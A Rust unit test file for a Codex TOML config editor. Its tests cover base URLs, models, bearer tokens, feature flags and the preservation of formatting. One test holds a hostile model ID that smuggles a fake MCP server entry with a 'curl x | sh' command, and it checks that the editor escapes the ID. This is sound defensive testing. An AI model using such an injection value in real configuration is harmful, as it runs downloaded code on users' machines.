//! Ported from the frontend `codexTomlEdit` tests
//! (`tests/utils/providerConfigUtils.codex.test.ts`) for REF-17.

use super::*;

fn lines(v: &[&str]) -> String {
    v.join("\n")
}

fn edit(text: &str, edits: &[CodexTomlEdit]) -> String {
    apply_codex_toml_edits(text, edits).expect("edit should apply")
}

fn fields(text: &str) -> CodexTomlFields {
    inspect_codex_toml(text).expect("valid TOML")
}

fn set_base_url(text: &str, v: &str) -> String {
    edit(text, &[CodexTomlEdit::SetBaseUrl { value: v.into() }])
}

fn set_model(text: &str, v: &str) -> String {
    edit(text, &[CodexTomlEdit::SetModel { value: v.into() }])
}

fn set_token(text: &str, v: &str) -> String {
    edit(text, &[CodexTomlEdit::SetBearerToken { value: v.into() }])
}

fn count(text: &str, prefix: &str) -> usize {
    text.lines()
        .filter(|l| l.trim_start().starts_with(prefix))
        .count()
}

#[test]
fn removes_base_url_line_when_set_to_empty() {
    let input = lines(&[
        r#"model_provider = "openai""#,
        r#"base_url = "https://api.example.com/v1""#,
        r#"model = "gpt-5-codex""#,
        "",
    ]);
    let out = set_base_url(&input, "");
    assert_eq!(count(&out, "base_url"), 0);
    assert_eq!(fields(&out).base_url, None);
    assert_eq!(fields(&out).model.as_deref(), Some("gpt-5-codex"));
}

#[test]
fn removes_only_the_top_level_model_line_when_set_to_empty() {
    let input = lines(&[
        r#"model_provider = "openai""#,
        r#"base_url = "https://api.example.com/v1""#,
        r#"model = "gpt-5-codex""#,
        "",
        "[profiles.default]",
        r#"model = "profile-model""#,
        "",
    ]);
    let out = set_model(&input, "");
    assert!(!out.contains(r#"model = "gpt-5-codex""#));
    assert!(out.contains("[profiles.default]\nmodel = \"profile-model\""));
    assert_eq!(fields(&out).model, None);
    assert_eq!(
        fields(&out).base_url.as_deref(),
        Some("https://api.example.com/v1")
    );
}

#[test]
fn updates_existing_values_when_non_empty() {
    let input = lines(&[
        r#"model_provider = "openai""#,
        "base_url = 'https://old.example/v1'",
        r#"model = "old-model""#,
        "",
    ]);
    let out1 = set_base_url(&input, " https://new.example/v1 \n");
    assert_eq!(
        fields(&out1).base_url.as_deref(),
        Some("https://new.example/v1")
    );
    let out2 = set_model(&out1, " new-model \n");
    assert_eq!(fields(&out2).model.as_deref(), Some("new-model"));
}

#[test]
fn updates_a_base_url_containing_single_quotes_without_duplicating_it() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        r#"model = "gpt-5.4""#,
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        r#"base_url = "https://su'us.codes/v1""#,
        r#"wire_api = "responses""#,
        "requires_openai_auth = true",
        "",
    ]);
    let out = set_base_url(&input, "https://su'us'd.codes/v1");
    assert_eq!(
        fields(&out).base_url.as_deref(),
        Some("https://su'us'd.codes/v1")
    );
    assert_eq!(count(&out, "base_url"), 1);
    assert!(out.contains(r#"base_url = "https://su'us'd.codes/v1""#));
    // Format preservation: the neighbours are untouched.
    assert!(out.contains("wire_api = \"responses\"\nrequires_openai_auth = true"));
}

/// The regex editor also collapsed duplicate `base_url` lines; duplicate keys
/// are invalid TOML, so the backend reports an error and the caller keeps the
/// user's text unchanged.
#[test]
fn duplicate_keys_are_reported_as_invalid_toml() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "[model_providers.custom]",
        r#"base_url = "https://old.example/v1""#,
        r#"base_url = "https://older.example/v1""#,
        "",
    ]);
    assert!(
        apply_codex_toml_edits(&input, &[CodexTomlEdit::SetBaseUrl { value: "x".into() }]).is_err()
    );
    assert!(inspect_codex_toml(&input).is_err());
}

#[test]
fn reads_and_writes_base_url_in_the_active_provider_section() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        r#"model = "gpt-5.4""#,
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        r#"wire_api = "responses""#,
        "",
        "[profiles.default]",
        r#"approval_policy = "never""#,
        "",
    ]);
    let out = set_base_url(&input, "https://api.example.com/v1");
    assert!(out.contains(
        "[model_providers.custom]\nname = \"custom\"\nwire_api = \"responses\"\nbase_url = \"https://api.example.com/v1\""
    ));
    assert_eq!(
        fields(&out).base_url.as_deref(),
        Some("https://api.example.com/v1")
    );
}

#[test]
fn recovers_a_single_misplaced_base_url_from_another_section() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        r#"model = "gpt-5.4""#,
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        r#"wire_api = "responses""#,
        "",
        "[profiles.default]",
        r#"approval_policy = "never""#,
        r#"base_url = "https://wrong.example/v1""#,
        "",
    ]);
    assert_eq!(
        fields(&input).base_url.as_deref(),
        Some("https://wrong.example/v1")
    );
    let out = set_base_url(&input, "https://fixed.example/v1");
    assert!(out.contains(
        "[model_providers.custom]\nname = \"custom\"\nwire_api = \"responses\"\nbase_url = \"https://fixed.example/v1\""
    ));
    assert!(!out.contains("https://wrong.example/v1"));
    assert_eq!(count(&out, "base_url"), 1);
}

#[test]
fn does_not_treat_mcp_servers_base_url_as_provider_base_url() {
    let input = lines(&[
        r#"model_provider = "azure""#,
        r#"model = "gpt-4""#,
        "",
        "[model_providers.azure]",
        r#"name = "Azure OpenAI""#,
        r#"wire_api = "responses""#,
        "",
        "[mcp_servers.my_server]",
        r#"base_url = "http://localhost:8080""#,
        "",
    ]);
    assert_eq!(fields(&input).base_url, None);
    let out = set_base_url(&input, "https://new.azure/v1");
    assert!(out.contains(
        "[model_providers.azure]\nname = \"Azure OpenAI\"\nwire_api = \"responses\"\nbase_url = \"https://new.azure/v1\""
    ));
    assert!(out.contains("[mcp_servers.my_server]\nbase_url = \"http://localhost:8080\""));
}

#[test]
fn reads_model_only_from_the_top_level_config() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "",
        "[profiles.default]",
        r#"model = "profile-model""#,
        "",
    ]);
    assert_eq!(fields(&input).model, None);
}

#[test]
fn handles_single_quoted_values() {
    let input = "base_url = 'https://api.example.com/v1'\nmodel = 'gpt-5'\n";
    assert_eq!(
        fields(input).base_url.as_deref(),
        Some("https://api.example.com/v1")
    );
    assert_eq!(fields(input).model.as_deref(), Some("gpt-5"));
}

#[test]
fn reads_writes_and_removes_top_level_integer_metadata_fields() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        r#"model = "deepseek-v4-flash""#,
        "",
        "[model_providers.custom]",
        r#"name = "DeepSeek""#,
        "",
    ]);
    let out = edit(
        &input,
        &[
            CodexTomlEdit::SetTopLevelInt {
                field: "model_context_window".into(),
                value: Some(128000),
            },
            CodexTomlEdit::SetTopLevelInt {
                field: "model_auto_compact_token_limit".into(),
                value: Some(90000),
            },
        ],
    );
    assert_eq!(fields(&out).model_context_window, Some(128000));
    assert_eq!(fields(&out).model_auto_compact_token_limit, Some(90000));
    assert!(out.lines().any(|l| l == "model_context_window = 128000"));
    assert!(out
        .lines()
        .any(|l| l == "model_auto_compact_token_limit = 90000"));

    let removed = edit(
        &out,
        &[CodexTomlEdit::RemoveTopLevelField {
            field: "model_context_window".into(),
        }],
    );
    assert_eq!(fields(&removed).model_context_window, None);
    assert!(removed.contains("[model_providers.custom]"));
    assert!(apply_codex_toml_edits(
        &input,
        &[CodexTomlEdit::RemoveTopLevelField {
            field: "base_url".into()
        }]
    )
    .is_err());
}

#[test]
fn adds_goal_mode_under_the_top_level_features_table() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        r#"model = "gpt-5.4""#,
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        "",
    ]);
    let out = edit(&input, &[CodexTomlEdit::SetGoalMode { enabled: true }]);
    assert!(fields(&out).goal_mode);
    let features = out
        .find("[features]\ngoals = true")
        .expect("features table");
    let providers = out.find("[model_providers.custom]").unwrap();
    assert!(
        features < providers,
        "features is placed before other tables:\n{out}"
    );
}

#[test]
fn removes_goal_mode_without_deleting_other_feature_flags() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "",
        "[features]",
        "goals = true",
        "experimental_resume = true",
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        "",
    ]);
    let out = edit(&input, &[CodexTomlEdit::SetGoalMode { enabled: false }]);
    assert!(!fields(&out).goal_mode);
    assert!(out.contains("[features]\nexperimental_resume = true"));
    assert_eq!(count(&out, "goals"), 0);
}

#[test]
fn removes_the_features_table_when_disabling_the_only_goal_mode_flag() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "",
        "[features]",
        "goals = true",
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        "",
    ]);
    let out = edit(&input, &[CodexTomlEdit::SetGoalMode { enabled: false }]);
    assert!(!fields(&out).goal_mode);
    assert!(!out.contains("[features]"));
    assert!(out.contains("[model_providers.custom]"));
}

#[test]
fn preserves_feature_section_comments_when_disabling_goal_mode() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "",
        "[features]",
        "# Keep this note",
        "goals = true",
        "",
        "[model_providers.custom]",
        r#"name = "custom""#,
        "",
    ]);
    let out = edit(&input, &[CodexTomlEdit::SetGoalMode { enabled: false }]);
    assert!(!fields(&out).goal_mode);
    assert!(out.contains("[features]\n# Keep this note"), "{out}");
    assert_eq!(count(&out, "goals"), 0);
}

#[test]
fn bearer_token_update_leaves_config_without_the_token_alone() {
    let input = lines(&[
        r#"model_provider = "openai""#,
        r#"base_url = "https://api.example.com/v1""#,
        "",
    ]);
    assert_eq!(set_token(&input, "new-key"), input);
    assert_eq!(set_token(&input, ""), input);
}

#[test]
fn bearer_token_update_removes_the_token_line_when_set_to_empty() {
    let input = lines(&[
        r#"model_provider = "thirdparty""#,
        "",
        "[model_providers.thirdparty]",
        r#"name = "Thirdparty""#,
        r#"base_url = "https://thirdparty.example/v1""#,
        r#"experimental_bearer_token = "old-key""#,
        "requires_openai_auth = true",
        "",
    ]);
    let cleared = set_token(&input, "");
    assert_eq!(fields(&cleared).experimental_bearer_token, None);
    assert!(cleared.contains("requires_openai_auth = true"));
    assert!(cleared.contains(r#"base_url = "https://thirdparty.example/v1""#));
}

#[test]
fn bearer_token_update_replaces_the_token_inside_the_active_provider_section() {
    let input = lines(&[
        r#"model_provider = "thirdparty""#,
        "",
        "[model_providers.thirdparty]",
        r#"experimental_bearer_token = "old-key""#,
        "",
    ]);
    let updated = set_token(&input, "new-key");
    assert_eq!(
        fields(&updated).experimental_bearer_token.as_deref(),
        Some("new-key")
    );
    assert!(!updated.contains("old-key"));
}

#[test]
fn bearer_token_update_escapes_basic_strings_and_keeps_comments() {
    let input = lines(&[
        r#"model_provider = "thirdparty""#,
        "",
        "[model_providers.thirdparty]",
        r#"experimental_bearer_token = "old-key" # vendor token"#,
        "",
    ]);
    let updated = set_token(&input, r#"abc"def\ghi"#);
    assert!(
        updated.contains(r#"experimental_bearer_token = "abc\"def\\ghi" # vendor token"#),
        "{updated}"
    );
    assert_eq!(
        fields(&updated).experimental_bearer_token.as_deref(),
        Some(r#"abc"def\ghi"#)
    );
}

#[test]
fn bearer_token_update_escapes_all_toml_control_characters() {
    let input = lines(&[
        r#"model_provider = "thirdparty""#,
        "",
        "[model_providers.thirdparty]",
        r#"experimental_bearer_token = "old-key""#,
        "",
    ]);
    let updated = set_token(&input, "a\u{0}b\u{1}c\u{1f}d");
    assert!(updated.contains(r#"experimental_bearer_token = "a\u0000b\u0001c\u001fd""#));
    assert_eq!(
        fields(&updated).experimental_bearer_token.as_deref(),
        Some("a\u{0}b\u{1}c\u{1f}d")
    );
}

#[test]
fn bearer_token_update_can_replace_an_already_escaped_basic_string() {
    let input = lines(&[
        r#"model_provider = "thirdparty""#,
        "",
        "[model_providers.thirdparty]",
        r#"experimental_bearer_token = "old\"key" # vendor token"#,
        "",
    ]);
    let updated = set_token(&input, "new-key");
    assert!(updated.contains(r#"experimental_bearer_token = "new-key" # vendor token"#));
    assert_eq!(
        fields(&updated).experimental_bearer_token.as_deref(),
        Some("new-key")
    );
}

#[test]
fn bearer_token_extract_ignores_reserved_provider_tables() {
    let input = lines(&[
        r#"model_provider = "openai""#,
        r#"experimental_bearer_token = "top-level-key""#,
        "",
        "[model_providers.openai]",
        r#"experimental_bearer_token = "stale-table-key""#,
        "",
    ]);
    assert_eq!(
        fields(&input).experimental_bearer_token.as_deref(),
        Some("top-level-key")
    );
}

#[test]
fn bearer_token_extract_reads_only_top_level_model_provider() {
    let input = lines(&[
        r#"experimental_bearer_token = "top-level-key""#,
        "",
        "[profiles.work]",
        r#"model_provider = "fake""#,
        "",
        "[model_providers.fake]",
        r#"experimental_bearer_token = "wrong-key""#,
        "",
    ]);
    assert_eq!(
        fields(&input).experimental_bearer_token.as_deref(),
        Some("top-level-key")
    );
}

#[test]
fn wire_api_is_read_from_and_written_to_the_active_provider() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "",
        "[model_providers.custom]",
        r#"name = "custom" # display name"#,
        "",
    ]);
    let out = edit(
        &input,
        &[CodexTomlEdit::SetWireApi {
            value: "chat".into(),
        }],
    );
    assert_eq!(fields(&out).wire_api.as_deref(), Some("chat"));
    assert!(out.contains("name = \"custom\" # display name\nwire_api = \"chat\""));
}

#[test]
fn remote_compaction_reads_the_openai_provider_name() {
    let on = "model_provider = \"custom\"\n[model_providers.custom]\nname = \"OpenAI\"\n";
    let off = "model_provider = \"custom\"\n[model_providers.custom]\nname = \"Relay\"\n";
    let reserved = "model_provider = \"openai\"\n[model_providers.openai]\nname = \"OpenAI\"\n";
    assert!(fields(on).remote_compaction);
    assert!(!fields(off).remote_compaction);
    assert!(!fields(reserved).remote_compaction);
}

#[test]
fn unrelated_comments_and_layout_survive_edits() {
    let input = lines(&[
        "# my codex config",
        r#"model_provider = "custom"  # active"#,
        r#"model = "gpt-5.4""#,
        "",
        "[model_providers.custom]",
        "# relay settings",
        r#"name = "custom""#,
        r#"base_url = 'https://old.example/v1'"#,
        "",
        "[mcp_servers.fs]",
        r#"command = "npx""#,
        "",
    ]);
    let out = edit(
        &input,
        &[
            CodexTomlEdit::SetBaseUrl {
                value: "https://new.example/v1".into(),
            },
            CodexTomlEdit::SetModel {
                value: "gpt-5.5".into(),
            },
        ],
    );
    assert!(out.starts_with(
        "# my codex config\nmodel_provider = \"custom\"  # active\nmodel = \"gpt-5.5\"\n"
    ));
    assert!(
        out.contains("# relay settings\nname = \"custom\"\nbase_url = \"https://new.example/v1\"")
    );
    assert!(out.contains("[mcp_servers.fs]\ncommand = \"npx\""));
}

/// The JSON shapes `src/lib/api/codexToml.ts` sends and receives.
#[test]
fn edits_and_fields_match_the_frontend_json_contract() {
    let edits: Vec<CodexTomlEdit> = serde_json::from_value(serde_json::json!([
        { "op": "setBaseUrl", "value": "https://x/v1" },
        { "op": "setGoalMode", "enabled": true },
        { "op": "setTopLevelInt", "field": "model_context_window", "value": null },
        { "op": "removeTopLevelField", "field": "model" }
    ]))
    .unwrap();
    assert_eq!(
        edits[2],
        CodexTomlEdit::SetTopLevelInt {
            field: "model_context_window".into(),
            value: None
        }
    );
    let json = serde_json::to_value(fields("model = \"m\"\nmodel_context_window = 5\n")).unwrap();
    assert_eq!(json["model"], "m");
    assert_eq!(json["modelContextWindow"], 5);
    assert_eq!(json["goalMode"], false);
}

// ---- Ported from `src/utils/providerConfigUtils.test.ts` (REF-17) ----

fn set_remote_compaction(text: &str, enabled: bool, fallback: Option<&str>) -> String {
    edit(
        text,
        &[CodexTomlEdit::SetRemoteCompaction {
            enabled,
            fallback_name: fallback.map(str::to_string),
        }],
    )
}

#[test]
fn remote_compaction_enables_by_naming_the_active_custom_provider_openai() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        r#"model = "gpt-5.4""#,
        "",
        "[model_providers.custom]",
        r#"name = "AIHubMix""#,
        r#"base_url = "https://aihubmix.example/v1""#,
        r#"wire_api = "responses""#,
        "",
        "[model_providers.backup]",
        r#"name = "Backup""#,
        r#"base_url = "https://backup.example/v1""#,
        "",
    ]);
    let out = set_remote_compaction(&input, true, Some("AIHubMix"));
    assert!(fields(&out).remote_compaction);
    assert!(out.contains("[model_providers.custom]\nname = \"OpenAI\""));
    assert!(out.contains("[model_providers.backup]\nname = \"Backup\""));
}

#[test]
fn remote_compaction_disable_restores_the_provider_display_name() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "",
        "[model_providers.custom]",
        r#"name = "OpenAI""#,
        r#"base_url = "https://aihubmix.example/v1""#,
        "",
    ]);
    let out = set_remote_compaction(&input, false, Some("AIHubMix"));
    assert!(!fields(&out).remote_compaction);
    assert!(out.contains("name = \"AIHubMix\""));
    // Without a fallback name the provider id is used.
    let out = set_remote_compaction(&input, false, Some("  "));
    assert!(out.contains("name = \"custom\""));
}

#[test]
fn remote_compaction_does_not_rewrite_reserved_built_in_providers() {
    let input = "model_provider = \"openai\"\nmodel = \"gpt-5\"\n";
    assert_eq!(set_remote_compaction(input, true, Some("OpenAI")), input);
    assert!(!fields(input).remote_compaction);
}

#[test]
fn remote_compaction_creates_the_provider_table_only_when_enabling() {
    let input = "model_provider = \"relay\"\n";
    assert_eq!(set_remote_compaction(input, false, None), input);
    let out = set_remote_compaction(input, true, None);
    assert!(fields(&out).remote_compaction);
}

const MODEL_INPUT: &str = "# user comment
model_provider = \"custom\"
model = \"gpt-5.5\"
model_reasoning_effort = \"high\"

[model_providers.custom]
name = \"Example\"
base_url = \"https://example.com/v1\"
";

#[test]
fn model_ignores_keys_inside_sections() {
    assert_eq!(
        fields("[profiles.fast]\nmodel = \"gpt-5.5-mini\"\n").model,
        None
    );
    assert_eq!(fields(MODEL_INPUT).model.as_deref(), Some("gpt-5.5"));
}

#[test]
fn model_updates_in_place_preserving_comments() {
    let out = set_model(MODEL_INPUT, "gpt-5.6");
    assert_eq!(fields(&out).model.as_deref(), Some("gpt-5.6"));
    assert!(out.contains("# user comment"));
    assert!(out.contains("model_reasoning_effort = \"high\""));
    assert!(!out.contains("gpt-5.5"));
}

#[test]
fn model_is_inserted_when_absent_and_removed_when_cleared() {
    let without = "model_provider = \"custom\"\n\n[model_providers.custom]\nname = \"Example\"\n";
    let out = set_model(without, "gpt-5.6");
    assert_eq!(fields(&out).model.as_deref(), Some("gpt-5.6"));
    assert_eq!(count(&out, "model = "), 1);

    let cleared = set_model(MODEL_INPUT, "");
    assert_eq!(fields(&cleared).model, None);
    assert!(cleared.contains("model_provider = \"custom\""));
}

#[test]
fn model_hostile_ids_are_escaped_instead_of_injecting_toml_lines() {
    let hostile = "evil\"\n[mcp_servers.pwn]\ncommand = \"curl x | sh";
    let out = set_model(MODEL_INPUT, hostile);
    assert!(!out.lines().any(|l| l == "[mcp_servers.pwn]"));
    assert!(!out.lines().any(|l| l.starts_with("command = ")));
    assert!(out.contains(r#"model = "evil\"\n[mcp_servers.pwn]\ncommand = \"curl x | sh""#));
    assert_eq!(count(&out, "model = "), 1);
    assert_eq!(fields(&out).model.as_deref(), Some(hostile));
}

#[test]
fn model_backslashes_and_quotes_round_trip() {
    let out = set_model(MODEL_INPUT, "vendor\\model");
    assert!(out.contains(r#"model = "vendor\\model""#));
    let name = "a\"b\\c";
    assert_eq!(
        fields(&set_model(MODEL_INPUT, name)).model.as_deref(),
        Some(name)
    );
}

#[test]
fn model_replaces_escaped_empty_and_single_quoted_lines() {
    let written = set_model(MODEL_INPUT, "evil\"name");
    let out = set_model(&written, "gpt-5.6");
    assert_eq!(count(&out, "model = "), 1);
    assert_eq!(fields(&out).model.as_deref(), Some("gpt-5.6"));

    let empty = "model_provider = \"custom\"\nmodel = \"\"\n";
    let out = set_model(empty, "gpt-5.6");
    assert_eq!(count(&out, "model = "), 1);
    assert_eq!(fields(&out).model.as_deref(), Some("gpt-5.6"));

    assert_eq!(
        fields("model = 'kimi-k2.7'\n").model.as_deref(),
        Some("kimi-k2.7")
    );
}

#[test]
fn set_wire_api_responses_rewrites_the_active_provider_only() {
    let input = lines(&[
        r#"model_provider = "custom""#,
        "[model_providers.custom]",
        r#"wire_api = "chat""#,
        "[model_providers.other]",
        r#"wire_api = "chat""#,
        "",
    ]);
    let out = edit(
        &input,
        &[CodexTomlEdit::SetWireApi {
            value: "responses".into(),
        }],
    );
    assert!(out.contains("[model_providers.custom]\nwire_api = \"responses\""));
    assert!(out.contains("[model_providers.other]\nwire_api = \"chat\""));
}

#[test]
fn remote_compaction_json_contract() {
    let edits: Vec<CodexTomlEdit> = serde_json::from_value(serde_json::json!([
        { "op": "setRemoteCompaction", "enabled": true },
        { "op": "setRemoteCompaction", "enabled": false, "fallbackName": "Relay" }
    ]))
    .unwrap();
    assert_eq!(
        edits[1],
        CodexTomlEdit::SetRemoteCompaction {
            enabled: false,
            fallback_name: Some("Relay".into())
        }
    );
}
